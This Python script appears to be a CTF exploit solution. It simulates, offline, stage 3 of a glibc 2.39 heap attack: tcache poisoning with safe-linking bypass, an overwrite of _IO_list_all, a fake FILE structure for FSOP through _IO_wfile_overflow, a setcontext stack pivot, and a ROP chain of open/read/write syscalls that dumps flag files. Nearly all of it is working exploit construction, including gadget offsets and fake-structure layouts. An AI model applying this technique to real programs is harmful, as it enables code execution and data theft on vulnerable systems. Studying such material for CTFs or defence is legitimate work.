#!/usr/bin/env python3
"""Stage 3 offline simulation: tcache poisoning -> _IO_list_all -> FSOP -> setcontext -> ROP."""
import struct, sys
sys.path.insert(0, '.')
from heapsim import HeapSim, p64, u64, req2size
import sim_full

# libc offsets (glibc 2.39 bundled)
IO_LIST_ALL   = 0x2054c0
IO_STDERR     = 0x2054e0
IO_WFILE_JUMPS= 0x203228
G_PIVOT       = 0x5ef84    # mov rsp, rbx; mov rdi, [rsp]; test rdi,rdi; je ..; call setcontext
SETCONTEXT    = 0x4a960
G_POP_RDI     = 0x10c08d
G_POP_RSI     = 0x110b7d
G_POP_RDX     = 0xb513c    # pop rdx; xor eax,eax; pop rbx; pop r12; pop r13; pop rbp; ret
G_POP_RAX     = 0xdd337
G_SYSCALL     = 0x99096
IO_WDOALLOCBUF= 0x8af50
IO_WFILE_OVF  = 0x8cf00
IO_FLUSH_ALL  = 0x961e0
IO_CLEANUP    = 0x968c0

def d32(b, o): return struct.unpack('<I', b[o:o+4])[0]

def build_region_b(libc, B, paths):
    """Build the 0x1000-byte Region B buffer."""
    F = B + 0x000
    W = B + 0x100
    V = B + 0x200
    L = B + 0x280
    E = B + 0x290
    S = B + 0x300
    R = B + 0x500
    STRS = B + 0xe00
    BUF = B + 0xf00
    buf = bytearray(0x1000)
    def wq(addr, val):
        o = addr - B
        buf[o:o+8] = p64(val)
    def wd(addr, val):
        o = addr - B
        buf[o:o+4] = struct.pack('<I', val & 0xffffffff)
    # fake FILE at F
    wq(F + 0x00, S)                  # flags dword = low32(S); [fp] used by pivot gadget
    wq(F + 0x68, 0)                  # _chain = NULL
    wq(F + 0x88, L)                  # lock pointer
    wq(F + 0xa0, W)                  # _wide_data
    wd(F + 0xc0, 1)                  # _mode = 1 (>0 -> wide branch)
    wq(F + 0xd8, libc + IO_WFILE_JUMPS)
    # wide_data at W
    wq(W + 0x18, 0)                  # _IO_write_base = 0
    wq(W + 0x20, 1)                  # _IO_write_ptr = 1 (> base)
    wq(W + 0x30, 0)                  # _IO_buf_base = 0
    wq(W + 0xe0, V)                  # _wide_vtable
    # wide_vtable at V
    wq(V + 0x68, libc + G_PIVOT)
    # lock at L: zeros (already)
    # fldenv area at E: control word 0x037f
    o = E - B
    buf[o:o+2] = struct.pack('<H', 0x037f)
    # setcontext struct at S
    wq(S + 0x28, 0)                  # r8
    wq(S + 0x30, 0)                  # r9
    wq(S + 0x48, 0)                  # r12
    wq(S + 0x50, 0)                  # r13
    wq(S + 0x58, 0)                  # r14
    wq(S + 0x60, 0)                  # r15
    wq(S + 0x68, 0)                  # rdi
    wq(S + 0x70, 0)                  # rsi
    wq(S + 0x78, 0)                  # rbp
    wq(S + 0x80, 0)                  # rbx
    wq(S + 0x88, 0)                  # rdx
    wq(S + 0x98, 0)                  # rcx
    wq(S + 0xa0, R)                  # rsp
    wq(S + 0xa8, libc + G_POP_RDI)   # rip
    wq(S + 0xe0, E)                  # fldenv ptr
    wd(S + 0x1c0, 0x1f80)            # mxcsr
    # strings
    str_addrs = []
    off = 0
    for pth in paths:
        str_addrs.append(STRS + off)
        buf[STRS - B + off: STRS - B + off + len(pth)] = pth
        off += (len(pth) + 0xf) & ~0xf
    marker = STRS + 0x80
    buf[STRS - B + 0x80: STRS - B + 0x80 + 8] = b'PWNED!\n\x00'
    # ROP chain at R
    rop = []
    def emit(*vals): rop.extend(vals)
    # write(1, marker, 7)
    emit(libc+G_POP_RDI, 1, libc+G_POP_RSI, marker, libc+G_POP_RDX, 7, 0,0,0,0, libc+G_POP_RAX, 1, libc+G_SYSCALL)
    for pa in str_addrs:
        # open(path, O_RDONLY)
        emit(libc+G_POP_RDI, pa, libc+G_POP_RSI, 0, libc+G_POP_RAX, 2, libc+G_SYSCALL)
        # read(3, BUF, 0x100)
        emit(libc+G_POP_RDI, 3, libc+G_POP_RSI, BUF, libc+G_POP_RDX, 0x100, 0,0,0,0, libc+G_POP_RAX, 0, libc+G_SYSCALL)
        # write(1, BUF, 0x100)
        emit(libc+G_POP_RDI, 1, libc+G_POP_RSI, BUF, libc+G_POP_RDX, 0x100, 0,0,0,0, libc+G_POP_RAX, 1, libc+G_SYSCALL)
    # exit(0)
    emit(libc+G_POP_RDI, 0, libc+G_POP_RAX, 60, libc+G_SYSCALL)
    assert rop[0] == libc + G_POP_RDI
    rop = rop[1:]  # first gadget is entered via setcontext rip; stack starts with its arg
    assert R - B + 8*len(rop) <= STRS - B, ('rop too big', len(rop))
    for i, v in enumerate(rop):
        wq(R + 8*i, v)
    return bytes(buf), F, S, W, V, R, BUF, str_addrs

def choose_target(libc, K, ws={0x09,0x0a,0x0b,0x0c,0x0d,0x20}):
    """Pick 16-aligned target near _IO_list_all whose safe-linked encoding has no WS bytes."""
    for toff in (0x2054c0, 0x2054b0, 0x2054a0, 0x205490, 0x205480):
        target = libc + toff
        enc = target ^ K
        b = p64(enc)
        if not any(x in ws for x in b):
            return toff, target, enc
    raise RuntimeError('no clean target encoding')

def run_stage3(verbose=True, base=0x555555554000, libc=0x7f1234500000):
    pr = print if verbose else (lambda *a, **k: None)
    sim, H, K, P, libc, rng = sim_full.run_1_2(verbose=False, base=base, libc=libc)
    # ---- Step A: consume T (exact fit 0x420), repair struct1 chunk header + B1 header ----
    data = bytearray(0x410)
    data[0x00:0x08] = p64(0)           # H+0x450 struct1 chunk prev_size
    data[0x08:0x10] = p64(0x51)        # H+0x458 struct1 chunk size (repair)
    data[0x10:0x30] = b'A'*0x20        # struct1 name
    data[0x30:0x38] = p64(H + 0x4b0)   # struct1->data = B1
    data[0x38:0x40] = b'x'*8           # struct1 notes
    data[0x50:0x58] = p64(0)           # B1 prev_size
    data[0x58:0x60] = p64(0x651)       # B1 size
    r = sim.upload(b'n', 0x410, bytes(data), b'x')
    pr('A upload slot2 (0x410 -> T):', r)
    assert r == 'uploaded into slot 2'
    assert sim.slots[2]['data'] == H + 0x450
    # ---- Step B: unload slot1 (frees B1 -> unsorted, struct1 -> tcache 0x50) ----
    r = sim.unload(1); pr('B unload slot1:', r)
    # ---- Step C: upload slot1 with Region B (0x1000 from top -> H+0xb80) ----
    B = H + 0xb80
    paths = [b'flag\x00', b'flag.txt\x00', b'/flag\x00', b'/flag.txt\x00',
             b'./flag\x00', b'/home/ctf/flag\x00']
    region_b, F, S, W, V, R, BUF, str_addrs = build_region_b(libc, B, paths)
    r = sim.upload(b'n', 0x1000, region_b, b'x')
    pr('C upload slot1 (0x1000 Region B):', r)
    assert r == 'uploaded into slot 1'
    assert sim.slots[1]['data'] == B, hex(sim.slots[1]['data'])
    # ---- Step D: unload slot2 (frees T -> unsorted, struct2 -> tcache 0x50) ----
    r = sim.unload(2); pr('D unload slot2:', r)
    # ---- Step D2: upload slot2 size 0x48 -> struct2, data splits T -> X=H+0x450 ----
    r = sim.upload(b'n', 0x48, b'\x00'*0x48, b'x')
    pr('D2 upload slot2 (0x48 -> X):', r)
    assert r == 'uploaded into slot 2'
    assert sim.slots[2]['data'] == H + 0x450, hex(sim.slots[2]['data'])
    # ---- Step E: unload slot2 -> tcache 0x50 = [X, struct2] ----
    r = sim.unload(2); pr('E unload slot2:', r)
    # ---- Step F: unload slot0 -> tcache 0x50 = [X, struct2, struct0] (head H) ----
    r = sim.unload(0); pr('F unload slot0:', r)
    head, cnt = sim.tcache[0x50]
    pr('  tcache 0x50 head=%#x count=%d' % (head, cnt))
    assert head == H and cnt == 3
    # ---- Step G: upload slot0 size 0x400 with long notes poisoning H+0xb00->fd ----
    toff, target, enc = choose_target(libc, K)
    pr('  poison target=%#x (libc+%#x) enc=%#x' % (target, toff, enc))
    notes = bytearray(b'A' * 0xad8) + p64(enc)
    assert len(notes) == 0xae0
    r = sim.upload(b'n', 0x400, b'\x00'*0x400, bytes(notes))
    pr('G upload slot0 (poison notes):', r)
    assert r == 'uploaded into slot 0'
    head, cnt = sim.tcache[0x50]
    assert head == H + 0xb00 and cnt == 2
    assert (sim.rq(H + 0xb00) ^ ((H + 0xb00) >> 12)) == target
    # ---- Step H: upload slot2 size 0x48 -> struct2, data = target (write _IO_list_all) ----
    payload = bytearray(0x48)
    poff = (libc + IO_LIST_ALL) - target
    assert 0 <= poff <= 0x40
    payload[poff:poff+8] = p64(F)
    if toff == 0x2054c0:
        payload[0x20:0x24] = struct.pack('<I', 0xfbad2086)   # keep stderr flags sane
    r = sim.upload(b'n', 0x48, bytes(payload), b'x')
    pr('H upload slot2 (0x48 -> target write):', r)
    assert r == 'uploaded into slot 2'
    assert sim.slots[2]['data'] == target, hex(sim.slots[2]['data'])
    assert sim.rq(libc + IO_LIST_ALL) == F
    pr('  _IO_list_all = %#x (fake FILE F=%#x)' % (sim.rq(libc + IO_LIST_ALL), F))
    # ---- verify FSOP chain ----
    ok, out = verify_fsop(sim, libc, F, BUF)
    pr('FSOP verify:', ok)
    pr('simulated output: %r' % out)
    assert ok
    assert b'PWNED!' in out and b'flag{test_flag}' in out
    return sim, H, libc, B, F, target, BUF, out

def verify_fsop(sim, libc, F, BUF, fake_fs=None):
    """Follow the exact glibc logic from _IO_list_all to the ROP chain and emulate syscalls."""
    if fake_fs is None:
        fake_fs = {b'flag': b'flag{test_flag}\n'}
    rd = sim.rd; rq = sim.rq
    fp = rq(libc + IO_LIST_ALL)
    if fp != F: return False, 'IO_list_all mismatch'
    flags = d32(rd(fp, 4), 0)
    # _IO_flush_all_lockp
    if flags & 0x8000 == 0:
        lock = rq(fp + 0x88)
        if not (sim.base <= lock < sim.base + len(sim.heap)): return False, 'bad lock'
    mode = d32(rd(fp + 0xc0, 4), 0)
    if mode <= 0: return False, 'mode<=0'
    wide = rq(fp + 0xa0)
    wbase = rq(wide + 0x18); wptr = rq(wide + 0x20)
    if not (wptr > wbase): return False, 'wide write ptr <= base'
    vt = rq(fp + 0xd8)
    if not (0x202ee0 <= vt - libc <= 0x202ee0 + 0x92f): return False, 'vtable check'
    ovf = rq(vt + 0x18)
    if ovf != libc + IO_WFILE_OVF: return False, 'not _IO_wfile_overflow'
    # _IO_wfile_overflow
    if flags & 8: return False, 'flags&8'
    wd = rq(fp + 0xa0)
    if rq(wd + 0x18) != 0: return False, 'wide write_base != 0'
    # _IO_wdoallocbuf
    if rq(wd + 0x30) != 0: return False, 'wide buf_base != 0'
    if flags & 2: return False, 'flags&2'
    wvt = rq(wd + 0xe0)
    doalloc = rq(wvt + 0x68)
    if doalloc != libc + G_PIVOT: return False, 'wide doallocate != pivot'
    # gadget: rsp = rbx = fp; rdi = [fp]; call setcontext(rdi)
    S = rq(fp)
    if S == 0: return False, 'S==0'
    # setcontext(S)
    rdx = S
    envp = rq(S + 0xe0)
    cw = struct.unpack('<H', rd(envp, 2))[0]
    mxcsr = d32(rd(S + 0x1c0, 4), 0)
    if mxcsr != 0x1f80: return False, 'mxcsr'
    rsp = rq(S + 0xa0)
    rip = rq(S + 0xa8)
    regs = {'rdi': rq(S + 0x68), 'rsi': rq(S + 0x70), 'rdx': rq(S + 0x88),
            'rcx': rq(S + 0x98), 'r8': rq(S + 0x28), 'r9': rq(S + 0x30)}
    # emulate ROP
    out = bytearray()
    fds = {0: b'stdin', 1: 'stdout', 2: 'stderr'}
    openfiles = {}
    nextfd = 3
    stack = [rsp]
    def popq():
        v = rq(stack[0]); stack[0] += 8; return v
    while True:
        if rip == libc + G_POP_RDI:
            regs['rdi'] = popq(); rip = popq()
        elif rip == libc + G_POP_RSI:
            regs['rsi'] = popq(); rip = popq()
        elif rip == libc + G_POP_RAX:
            regs['rax'] = popq(); rip = popq()
        elif rip == libc + G_POP_RDX:
            regs['rdx'] = popq()
            for _ in range(4): popq()  # rbx, r12, r13, rbp
            rip = popq()
        elif rip == libc + G_SYSCALL:
            nr = regs.get('rax', 0)
            if nr == 2:  # open
                path = b''
                p = regs['rdi']
                while True:
                    c = rd(p, 1)
                    if c == b'\x00': break
                    path += c; p += 1
                if path in fake_fs:
                    openfiles[nextfd] = fake_fs[path]
                    regs['rax'] = nextfd; nextfd += 1
                else:
                    regs['rax'] = (1 << 64) - 2  # -ENOENT
            elif nr == 0:  # read
                fd = regs['rdi']; n = regs['rdx']; dst = regs['rsi']
                data = openfiles.get(fd, b'')
                # fd 3 may be reused: emulate per-fd content with offset
                if fd in openfiles:
                    # simplistic: first read returns whole content, then empty
                    chunk = openfiles.pop(fd)
                    openfiles[fd] = b''
                    chunk = chunk[:n]
                    sim.wr(dst, chunk)
                    regs['rax'] = len(chunk)
                else:
                    regs['rax'] = (1 << 64) - 9
            elif nr == 1:  # write
                fd = regs['rdi']; n = regs['rdx']; src = regs['rsi']
                data = rd(src, n)
                if fd == 1: out.extend(data)
                regs['rax'] = n
            elif nr == 60:  # exit
                return True, bytes(out)
            else:
                return False, 'unexpected syscall %d' % nr
            rip = popq()
        else:
            return False, 'unexpected rip %#x' % rip

if __name__ == '__main__':
    run_stage3(verbose=True)
